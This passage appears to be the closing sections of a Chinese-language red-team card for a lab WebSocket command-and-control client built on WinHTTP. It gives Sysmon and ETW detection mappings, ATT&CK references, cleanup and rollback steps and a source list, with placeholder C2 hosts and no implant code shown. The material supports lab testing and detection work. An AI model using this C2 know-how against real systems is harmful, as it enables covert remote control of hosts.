- 主机侧：Sysmon 事件 ID 3（NetworkConnect，默认禁用，需按目标端口/映像选择性开启）记录 `Image`、`ProcessGuid`、`Protocol`、`SourceIp`、`DestinationIp`、`DestinationPort`，表现为同一进程对 `<C2_HOST>:<C2_PORT>` 的持续外连与周期性重连；事件 ID 22（DnsQuery）在 `<C2_HOST>` 为域名时记录 `QueryName`、`QueryResults`、`Image`、`ProcessId`；事件 ID 1（ProcessCreate，命令行与哈希）与事件 ID 7（ImageLoad，加载 `winhttp.dll`）；本卡不写盘，事件 ID 11（FileCreate）仅在用户放置配置或重定向日志时出现。字段说明见 [Sysmon 事件（Microsoft Learn）](https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events)。
- WinHTTP ETW：WinHTTP 栈的调试追踪可用 `netsh trace start ... provider=Microsoft-Windows-WinHttp` 采集（第三方 Broadcom 知识库的 WinHTTP 事件日志步骤）；Wireshark 的 `etwdump` 把 `Microsoft-Windows-WebIO` 列为 WinHTTP 的加密前（pre-encryption）捕获提供程序。两个提供程序的具体事件 ID/任务字段随系统版本与 manifest 变化，本机未抓取，**精确事件号与字段写卡时回填**。
- ATT&CK 对照：T1071.001（Application Layer Protocol: Web Protocols，命令与控制战术，`https://attack.mitre.org/techniques/T1071/001/`，2026-12-22 核对）与 T1573.001（Encrypted Channel: Symmetric Cryptography，与 D04 第 15 节一致，未单独抓取页面）。库内可衔接资料：[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)（§2.2 HTTP(S)/Malleable profile、§2.3 TLS 指纹）、[WebSocket 连接与消息：检测映射](../../../../Web安全/WebSocket连接与消息/检测映射.md)（握手字段、帧违规、关闭码与非浏览器进程连接）、[控制通道的审计、隔离、可停止性与检测关联](../../控制通道审计隔离与停止条件.md)（出站与回连路径、停用与清理）、[Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)；库内专门的 ATT&CK 技术映射条目：写卡时回填。

## 清理与回滚

- 停止程序：前台运行时按 Ctrl+C（停止标志在 ≤100 ms 分片内生效，发 Close(1000) 后退出 0 并写 `ws.stop`），或在隔离靶场用 `taskkill /IM WebSocketC2.exe /F` 结束自建进程；用 `tasklist | findstr WebSocketC2` 确认没有残留进程。
- 删除编译产物与临时文件：`WebSocketC2.exe`、`WebSocketC2.obj`、运行日志重定向文件（如 `ws.jsonl`）、为编译临时创建的 `cskf.json`；确认仓库与工作目录中没有这些文件。
- 清除令牌：删除当前 shell 会话中的 `CSKF_AUTH_TOKEN`（Bash `unset CSKF_AUTH_TOKEN`，PowerShell `Remove-Item Env:CSKF_AUTH_TOKEN`），在服务端轮换或吊销测试令牌并同步修改未入库的本地配置；检查重定向日志中不含令牌（程序只写 `token=***`，不记录帧载荷与 `Authorization` 头）。
- 清理靶场服务端与证书（按 D04 第 16 节）：停止自研服务端并确认 `<C2_PORT>` 不再监听、关闭 `/ws` 长连接并清空测试会话/任务/结果数据；若为自签测试 CA 导入过测试机信任库，从“受信任的根证书颁发机构”删除该测试证书（或删除测试虚拟机快照），删除 `<TLS_CA>`、`<TLS_CERT>`、`<TLS_KEY>` 等实验文件；如曾修改系统代理或 PAC，恢复原设置；如显式用过 `--proxy-url` 指向的测试代理，一并停止。
- 清理观测残留：删除为排查而采集的 ETW/抓包文件（`.etl`、`.pcapng`）、代理日志副本与临时放行规则；确认防火墙没有为 `<C2_PORT>` 保留测试放行项。
- 复验：对 `<C2_HOST>:<C2_PORT>` 的测试连接（如 `Test-NetConnection <C2_HOST> -Port <C2_PORT>`）应失败；`Get-ChildItem` 检查工作目录只剩源码；在普通新会话中确认 `CSKF_*` 环境变量不存在、系统代理设置与快照一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、配置注入、日志字段、退出码与短码。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：`beacon`/`task`/`result`/`ack`/`error` 信封字段、`enc` 编码、4 字节长度前缀与分片重组规则。
- [自研 HTTP(S) C2 服务端 API 契约](../server/API契约.md)（R-C2X-D04）：第 10.2 节 WebSocket 语义映射（`/ws` 握手、鉴权、首帧 register、帧承载、关闭码）与第 3 节 register JSON。
- [控制通道与远程任务代码卡 README](../README.md)：目录导航与 R-C2X-08 的用途、依赖说明。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[WebSocket 连接与消息：检测映射](../../../../Web安全/WebSocket连接与消息/检测映射.md)、[WebSocket 连接与消息：机制与源码拆解](../../../../Web安全/WebSocket连接与消息/机制与源码拆解.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)：检测观测衔接资料（均只作相对链接，未复制其内容）。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-08 需求行、使用说明与完成标准。

### 官方文档与第三方资料（取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft Learn：WinHttpWebSocketCompleteUpgrade | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpwebsocketcompleteupgrade> | 签名、`WinHttpReceiveResponse` 且状态码 101 之后调用、返回 WebSocket 句柄、原请求句柄可关闭；属于 Windows 8+ WebSocket API |
| Microsoft Learn：WinHttpWebSocketSend | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpwebsocketsend> | 签名、返回 `DWORD`（`NO_ERROR` 表示成功，不是 BOOL）、buffer 类型（`UTF8_MESSAGE`/`BINARY_MESSAGE`/分片类型）、客户端帧掩码由栈完成 |
| Microsoft Learn：WinHttpWebSocketReceive | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpwebsocketreceive> | 签名、缓冲与 `WINHTTP_WEB_SOCKET_BUFFER_TYPE` 出参、FRAGMENT 未完/MESSAGE 结束语义、`CLOSE` 后查询关闭状态、取消与错误码 |
| Microsoft Learn：WinHttpWebSocketClose | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpwebsocketclose> | 签名、关闭码参数、只发 Close 帧不释放句柄、需另调 `WinHttpCloseHandle` |
| Microsoft Learn：WinHttpWebSocketShutdown | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpwebsocketshutdown> | 签名与半关闭发送方向语义（本卡未使用） |
| Microsoft Learn：WinHttpWebSocketQueryCloseStatus | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpwebsocketqueryclosestatus> | 签名、仅可在收到 Close 帧或 Close 成功后调用、关闭码与 UTF-8 原因（≤123 字节） |
| Microsoft Learn：WINHTTP_WEB_SOCKET_BUFFER_TYPE | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/ne-winhttp-winhttp_web_socket_buffer_type> | 枚举取值：`BINARY_MESSAGE`、`BINARY_FRAGMENT`、`UTF8_MESSAGE`、`UTF8_FRAGMENT`、`CLOSE`；无 Ping/Pong 取值 |
| Microsoft Learn：WINHTTP_WEB_SOCKET_CLOSE_STATUS | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/ne-winhttp-winhttp_web_socket_close_status> | 关闭码常量名：1000、1001、1002、1003、1005、1006、1007、1008、1009、1011、1015 等 |
| Microsoft Learn：WinHttpSetOption 与 Option Flags | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsetoption>、<https://learn.microsoft.com/en-us/windows/win32/winhttp/option-flags> | 选项适用句柄类型；`WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET`、`WINHTTP_OPTION_PROXY`、`WINHTTP_OPTION_WEB_SOCKET_KEEPALIVE_INTERVAL`（默认 30000 ms、最小 15000 ms）、`WINHTTP_OPTION_WEB_SOCKET_CLOSE_TIMEOUT`（默认 10 s） |
| Microsoft Learn：WinHttpOpen | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpopen> | 签名、`WINHTTP_ACCESS_TYPE_*`（`AUTOMATIC_PROXY` 为 Windows 8.1+）、`User-Agent` 参数、返回 `HINTERNET` |
| Microsoft Learn：WinHttpConnect、WinHttpOpenRequest、WinHttpAddRequestHeaders | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpconnect>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpopenrequest>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpaddrequestheaders> | 连接句柄、`WINHTTP_FLAG_SECURE` 启用 TLS、`WINHTTP_ADDREQ_FLAG_ADD`/`WINHTTP_ADDREQ_FLAG_REPLACE` 附加 `Authorization` |
| Microsoft Learn：WinHttpSendRequest、WinHttpReceiveResponse、WinHttpQueryHeaders | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsendrequest>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpreceiveresponse>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpqueryheaders> | 无请求体发送、接收响应头、`WINHTTP_QUERY_STATUS_CODE` 与 `WINHTTP_QUERY_FLAG_NUMBER` 读取状态码 |
| Microsoft Learn：WinHttpSetTimeouts | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsettimeouts> | 解析/连接/发送/接收四类超时及其默认值 |
| RFC 6455：The WebSocket Protocol | <https://www.rfc-editor.org/rfc/rfc6455.html> | §4.2 握手（`Sec-WebSocket-Key`、`Sec-WebSocket-Version: 13`、`Sec-WebSocket-Accept`）、§5.1 客户端帧必须掩码/服务端不得掩码、§5.5 控制帧 ≤125 字节且不得分片、§5.6 文本帧须合法 UTF-8、§7.4.1 关闭码语义（页面抓取在 §7.1 后截断，关闭码另用 IANA 注册表核对） |
| IANA：WebSocket Protocol Registries（Close Code Number Registry、Opcode Registry） | <https://www.iana.org/assignments/websocket/websocket.txt> | 关闭码 1000 Normal Closure、1001 Going Away、1002 Protocol error、1003 Unsupported Data、1005 No Status Rcvd、1006 Abnormal Closure、1007 Invalid frame payload data、1008 Policy Violation、1009 Message Too Big、1011 Internal Error、1015 TLS handshake；opcode 1/2/8/9/10；注册表最后更新 2026-12-10 |
| Microsoft Learn：Sysmon 事件 | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | 事件 ID 3（Network Connect，默认禁用）、事件 ID 22（DNS Query）字段与用途 |
| MITRE ATT&CK：T1071.001 | <https://attack.mitre.org/techniques/T1071/001/> | Application Layer Protocol: Web Protocols（命令与控制战术） |
| Broadcom 知识库：WinHTTP 事件日志采集（第三方） | <https://knowledge.broadcom.com/external/article/408073/how-to-generate-a-winhttp-event-log-for.html> | `netsh trace start ... provider=Microsoft-Windows-WinHttp` 的采集用法（沿用库内已交付卡所列 URL，本次未重新抓取） |
| Wireshark Wiki：CaptureSetup/ETW/HTTPS（第三方） | <https://wiki.wireshark.org/CaptureSetup/ETW/HTTPS> | `etwdump` 将 `Microsoft-Windows-WebIO` 列为 WinHTTP 的 pre-encryption 提供程序（沿用库内已交付卡所列 URL，本次未重新抓取） |

说明：Microsoft Windows-classic-samples 的 `WinhttpWebsocket` 示例（调用顺序 `WinHttpSetOption(WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET)` → `WinHttpSendRequest` → `WinHttpReceiveResponse` → 检查 101 → `WinHttpWebSocketCompleteUpgrade`）只经检索结果中的第三方文章与问答引用核对，仓库页面本次未能抓取，故不列 URL；实现以 Microsoft Learn 各 API 页为准。

### 许可

本卡源码与文字为项目原创内容，采用 MIT 许可，编写日期 2026-12-22。Windows SDK、WinHTTP 文档、Sysmon 文档与 RFC 6455 归各自发布方所有，IANA 注册表由 IANA 维护，ATT&CK 归 The MITRE Corporation 所有，第三方知识库与 Wiki 内容归各自发布方所有，仅作出处标注，未复制其代码或正文。示例中的 `sid`、`tid`、令牌、时间戳、主机名与用户名均为虚构测试值；文中不含真实 C2 地址、真实令牌、凭据与密钥。

取得日期：2026-12-22。
